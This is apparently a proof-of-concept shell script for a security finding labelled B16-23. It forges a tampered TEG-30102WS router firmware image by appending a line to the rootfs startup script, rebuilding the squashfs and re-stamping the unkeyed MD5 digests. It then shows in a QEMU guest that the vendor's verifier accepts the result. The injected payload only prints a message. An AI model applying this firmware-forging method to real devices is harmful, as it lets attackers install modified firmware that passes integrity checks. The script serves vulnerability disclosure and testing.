#!/usr/bin/env bash
# B16-23 PoC, end to end, on the Tsinghua server:
#   unpack -> verify the official digests -> forge a tampered image (MD5 re-stamp) and a
#   control -> run the unmodified vendor verifier on all three inside a full-system QEMU guest.
#
# usage: bash poc/run_all.sh <FW_TEG-30102WS_v1(1.00.21).zip> <scratch dir>     (KEEP=1 keeps the scratch dir)
# The firmware file is only read. Everything else is written under <scratch dir>.
set -euo pipefail
export PATH=$HOME/.conda/envs/iotverify/bin:$PATH
FWZ=$(realpath "$1"); W=$2; HERE=$(cd "$(dirname "$0")" && pwd)
[ ! -e "$W" ] || { echo "scratch dir $W already exists" >&2; exit 2; }
mkdir -p "$W/zip" "$W/tamper" "$W/emu/b16"
unzip -o -q "$FWZ" -d "$W/zip"
FW=$W/zip/1.00.21.mfi
sha256sum "$FWZ" "$FW"
echo '== official image: every digest is an unkeyed MD5'
python3 -I "$HERE/mfi_tool.py" info "$FW"
python3 -I "$HERE/mfi_tool.py" verify "$FW"

echo '== unpack squashfs layers (payload offsets of the TLV chain printed by "info")'
for off in 1703228 2037325 6989535 11384652 11921348; do
  unsquashfs -lln -o "$off" "$FW" > "$W/$off.ls"
  unsquashfs -processors 2 -no-progress -d "$W/fs-$off" -o "$off" "$FW" >/dev/null 2>&1 || true
done

echo '== tamper: one line added to the rootfs /etc/init.d/rcS, squashfs rebuilt, MD5 re-stamped (no key)'
cp -a "$W/fs-2037325" "$W/tamper/tree"
printf '\n# B16-23 PoC: attacker-added line in the firmware rootfs\necho "B16-23 PoC: tampered firmware running, uid=$(id -u), kernel=$(uname -r)" > /dev/console\n' >> "$W/tamper/tree/etc/init.d/rcS"
mksquashfs "$W/tamper/tree" "$W/tamper/rootfs_patched.sqfs" -comp xz -b 131072 -noappend -all-root -no-progress -no-xattrs >/dev/null
E=$W/emu
python3 -I "$HERE/mfi_tool.py" forge "$FW" "$E/b16/forged.mfi" --replace-tlv "2:$W/tamper/rootfs_patched.sqfs"
python3 -I "$HERE/mfi_tool.py" verify "$E/b16/forged.mfi"
python3 -I "$HERE/mfi_tool.py" forge "$FW" "$E/b16/forged_nostamp.mfi" --replace-tlv "2:$W/tamper/rootfs_patched.sqfs" --no-restamp

echo '== harness (mipsel soft-float, no libc) + initramfs (vendor rootfs, vendor /sbin/init and inittab)'
cp "$FW" "$E/b16/orig.mfi"
cp "$HERE/emu/guest_fwcheck.sh" "$E/b16/"
for t in orig forged forged_nostamp; do "$HERE/build_fwcheck.sh" "$E/b16/fwcheck_$t.so" "/b16/$t.mfi" >/dev/null; done
cp "$HERE/emu/init.sh" "$W/init"
printf '::sysinit:/b16/guest_fwcheck.sh\n' > "$W/inittab_extra.txt"
ADDS="--add=/etc/init.d/rcS=$W/tamper/tree/etc/init.d/rcS:0755 --add=/b16/guest_fwcheck.sh=$E/b16/guest_fwcheck.sh:0755"
for t in orig forged forged_nostamp; do
  ADDS+=" --add=/b16/$t.mfi=$E/b16/$t.mfi:0644 --add=/b16/fwcheck_$t.so=$E/b16/fwcheck_$t.so:0755"
done
# shellcheck disable=SC2086
python3 -I "$HERE/emu/mkinitramfs.py" "$W" "$E/system.cpio.gz" $ADDS

echo '== full-system QEMU (Malta): vendor firmware_check() on the three images'
python3 -I "$HERE/emu/run_fullsystem.py" "$E/system.cpio.gz" "$E/run1" --timeout 150
tr -d '\r' < "$E/run1.console.log" | grep -E 'B16-23 PoC|^--- image|\(ACCEPTED|\(REJECTED|^--- switch_app exit status'
[ "${KEEP:-0}" = 1 ] || rm -rf -- "$W"
